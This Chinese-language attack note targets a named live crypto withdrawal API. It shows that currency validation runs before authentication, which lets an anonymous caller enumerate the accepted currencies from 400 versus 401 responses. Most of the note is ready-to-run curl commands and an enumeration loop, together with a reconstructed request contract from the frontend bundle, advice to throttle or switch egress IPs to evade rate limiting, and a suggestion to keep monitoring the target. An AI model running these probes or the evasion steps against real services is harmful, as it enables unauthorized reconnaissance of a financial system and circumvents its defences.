# whale-promo.io /withdraw/request 鉴权前 currency 枚举 oracle

目标：https://api.whale-promo.io
接口：POST /withdraw/request（Fastify）

## 结论

Fastify JSON schema 对 `currency` 的枚举校验发生在鉴权中间件之前：
- 非法币种 → `400 {"message":"body/currency must be equal to one of the allowed values"}`（schema 层拒绝）
- 合法币种 → `401 {"message":"Unauthorized without device"}`（进入鉴权层）

于是可完全匿名枚举出款币种白名单，并借 required 字段差分还原请求体契约。
影响限于信息泄露：没有会话，无法真正发起提现。金额区间、地址正则、network 枚举均在鉴权之后，匿名不可测。

## 前置

- 网络可达 api.whale-promo.io:443
- 无需账号 / Cookie / Token / X-Device / X-Lang
- 直连：`curl --noproxy '*'`（走代理可能落到不同边缘，回显不一致）
- 节流：每请求 1.5s，避免边缘 429

## 判据（两条)

| 响应 | 含义 |
|---|---|
| 400 `body/currency must be equal to one of the allowed values` | currency 不在白名单，schema 在鉴权前拒绝 |
| 401 `Unauthorized without device` | currency 合法，schema 通过，卡在鉴权 |

注意：携带不同缺失头时 401 文案会变（`Unauthorized without device` / `Unauthorized without lang` / `Unauthorized`），都属于 schema 已通过，不影响判据。

## 已确认白名单（17 个，大小写敏感）

```
USDT USDC BTC mBTC ETH TON SOL BNB TRUMP BONK NOT USD1 CUSD CELO BRL TRX WHALE
```

## 复现

```bash
API=https://api.whale-promo.io
ADDR=TAbUBKg2o2U3Y2UETxuhY861ERTrpVs9v6   # 任意符合格式的占位地址即可

# 基线：非法币种
curl -s --noproxy '*' -X POST "$API/withdraw/request" \
  -H 'Content-Type: application/json' \
  -d "{\"currency\":\"DOGE\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}"
# → 400 {"message":"body/currency must be equal to one of the allowed values"}

# 基线：合法币种
curl -s --noproxy '*' -X POST "$API/withdraw/request" \
  -H 'Content-Type: application/json' \
  -d "{\"currency\":\"USDT\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}"
# → 401 {"message":"Unauthorized without device"}

# 枚举
for c in USDT USDC BTC mBTC ETH TON SOL BNB TRUMP BONK NOT USD1 CUSD CELO BRL TRX WHALE; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --noproxy '*' \
    -X POST "$API/withdraw/request" -H 'Content-Type: application/json' \
    -d "{\"currency\":\"$c\",\"amount\":10,\"address\":\"$ADDR\",\"network\":\"TRC-20\"}")
  echo "$c $code"      # 401 = 在白名单，400 = 不在
  sleep 1.5
done
```

## 请求体契约（由 400 required 差分 + 前端 bundle 还原）

```
POST /withdraw/request
Content-Type: application/json

{
  "currency": "<枚举值>",
  "network":  "<网络，如 TRC-20 / ERC-20 / BEP-20 / SOL / TON>",
  "amount":   <整数，1e9 原子单位>   // 前端常量 Uee = 1e9，amount = 显示数量 * 1e9
  "address":  "<收款地址>"
}
```

必填关系：currency → address → amount（逐字段补全会从 400 required 推进到 401）。
`network` 反直觉地不是 schema 必填（缺省仍 401），实际校验在鉴权后。
前端调用形态：`http.post("/withdraw/request", {currency, network, amount, address})`。

## 反向对照：哪些不在鉴权前校验

以下全部返回 401，说明它们都在鉴权之后才校验：

- amount = 4.99 / 0 / -1 / 50001（下限 $5、上限 $50k 均在业务层，非 schema）
- address = "" / "x" / null
- network = "BOGUS" / 缺失

因此匿名阶段拿不到任何金额阈值/地址正则/通道枚举，只有 currency 白名单。

## 常见失败原因

- **429 / 边缘拦截页**：请求太密。降速到 ≥1.5s，或换出口 IP。
- **400 但文案是 required 'xxx'**：说明 currency 已通过，是别的必填字段缺失；据此继续差分。
- **401 文案不同**：缺的设备/语言头不同，仍表示 schema 通过。
- **全部 400 / 5xx**：目标可能改了 schema 或加了前置 WAF，先重跑基线确认路由存活。
- **拿代理跑出现不一致结果**：不同边缘节点配置可能不同，固定直连复测。

## 延伸

- 链路级还原（出款无商户号/签名、金额换算、Centrifugo balanceUpdate 对账）见本库条目 id=980。
- 该 oracle 也可作为长期监控：目标上线新币种/新通道时，400→401 会变化。
